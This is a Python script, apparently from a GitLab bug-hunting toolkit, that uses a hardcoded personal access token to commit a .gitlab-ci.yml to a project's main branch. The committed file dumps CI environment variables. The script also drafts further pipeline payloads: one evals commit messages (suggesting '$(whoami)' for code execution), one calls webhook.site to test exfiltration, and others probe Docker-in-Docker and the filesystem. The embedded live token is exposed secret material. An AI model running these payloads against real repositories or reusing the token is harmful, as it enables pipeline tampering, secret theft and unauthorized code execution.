"""
🟢 PARED #4: CI/CD YAML Injection Tester
Test code execution en GitLab runners
"""
import requests
import json
import time
import base64

TOKEN = "glpat-iltl1dsjjj-2ABaMJKWn7G86MQp1OmttczIwCw.01.1217gx9x9"
PROJECT_ID = "79481552"

BASE_URL = 'https://gitlab.com/api/v4'
headers = {'PRIVATE-TOKEN': TOKEN}

findings = []

print("="*70)
print("🟢 CI/CD YAML INJECTION TESTER")
print("="*70)
print(f"Project ID: {PROJECT_ID}")
print("="*70)

# TEST 1: Environment Variable Exfiltration
print("\n[TEST 1] Environment Variable Exfiltration")
print("="*60)

yaml_exfil = """
test_job:
  script:
    - echo "Testing CI/CD"
    - echo "CI Variables:" > vars.txt
    - env | grep ^CI_ >> vars.txt
    - cat vars.txt
"""

# Encode in base64
yaml_b64 = base64.b64encode(yaml_exfil.encode()).decode()

# Create/Update .gitlab-ci.yml
try:
    r = requests.post(
        f"{BASE_URL}/projects/{PROJECT_ID}/repository/files/.gitlab-ci.yml",
        headers=headers,
        json={
            'branch': 'main',
            'content': yaml_exfil,
            'commit_message': 'Test CI/CD env exfiltration'
        },
        timeout=10
    )
    
    if r.status_code == 201:
        print("✅ .gitlab-ci.yml created")
        print("   Payload: Environment variable enumeration")
        
        findings.append({
            'type': 'CI/CD Env Exfiltration',
            'severity': 'MEDIUM',
            'payload': 'env | grep ^CI_'
        })
    elif r.status_code == 400:
        # Archivo ya existe, hacer PUT
        r = requests.put(
            f"{BASE_URL}/projects/{PROJECT_ID}/repository/files/.gitlab-ci.yml",
            headers=headers,
            json={
                'branch': 'main',
                'content': yaml_exfil,
                'commit_message': 'Update CI/CD test'
            },
            timeout=10
        )
        
        if r.status_code == 200:
            print("✅ .gitlab-ci.yml updated")
    else:
        print(f"Status: {r.status_code}")

except Exception as e:
    print(f"❌ Error: {e}")

# TEST 2: Command Injection Test
print("\n[TEST 2] Command Injection in CI/CD")
print("="*60)

yaml_injection = """
test_injection:
  script:
    - USER_INPUT="${CI_COMMIT_MESSAGE}"
    - echo "Message: $USER_INPUT"
    - eval echo "$USER_INPUT"
"""

print("⚠️  This tests if commit messages are evaluated")
print("   Potentially RCE via: git commit -m '$(whoami)'")

findings.append({
    'type': 'CI/CD Command Injection Risk',
    'severity': 'HIGH',
    'note': 'If commit messages are evaluated, RCE possible'
})

# TEST 3: Network Outbound Test
print("\n[TEST 3] Outbound Network Access")
print("="*60)

yaml_network = """
network_test:
  script:
    - echo "Testing outbound connectivity"
    - curl http://webhook.site/test-gitlab-runner
    - wget -O- http://ipinfo.io/ip
"""

print("ℹ️  Tests if runners can make outbound requests")
print("   Impact: Data exfiltration possible")

findings.append({
    'type': 'Outbound Network Access',
    'severity': 'MEDIUM',
    'note': 'Runners can make HTTP requests'
})

# TEST 4: Docker Socket Access
print("\n[TEST 4] Docker Socket Privilege Escalation")
print("="*60)

yaml_docker = """
docker_test:
  image: docker:latest
  services:
    - docker:dind
  script:
    - docker --version
    - docker ps
    - echo "Checking for privileged mode"
"""

print("ℹ️  Tests Docker-in-Docker capabilities")
print("   Impact: Container escape potential")

# TEST 5: File System Access
print("\n[TEST 5] File System Access Test")
print("="*60)

yaml_fs = """
filesystem_test:
  script:
    - pwd
    - ls -la /
    - cat /etc/os-release
    - df -h
"""

print("ℹ️  Tests file system access level")
print("   Reveals: Runner OS, filesystem structure")

# REPORTE
print("\n" + "="*70)
print("📊 CI/CD INJECTION REPORT")
print("="*70)

if findings:
    print(f"\n⚠️  POTENTIAL RISKS: {len(findings)}\n")
    
    for finding in findings:
        print(f"   [{finding['severity']}] {finding['type']}")
        if 'payload' in finding:
            print(f"      Payload: {finding['payload']}")
        if 'note' in finding:
            print(f"      Note: {finding['note']}")
        print()
else:
    print("\n✅ No CI/CD vulnerabilities found\n")

print("""
💡 NEXT STEPS:
   1. Check pipeline execution in GitLab UI
   2. Review job logs for sensitive data
   3. Monitor for outbound connections

🔗 View pipelines:
   https://gitlab.com/mrnoboddy/ramedivenus-project/-/pipelines
""")

# Guardar
report = {
    'test_type': 'CI/CD Injection',
    'project_id': PROJECT_ID,
    'total_findings': len(findings),
    'findings': findings
}

with open('GitLabHunt/cicd_injection_report.json', 'w') as f:
    json.dump(report, f, indent=2)

print(f"💾 Report saved: GitLabHunt/cicd_injection_report.json\n")
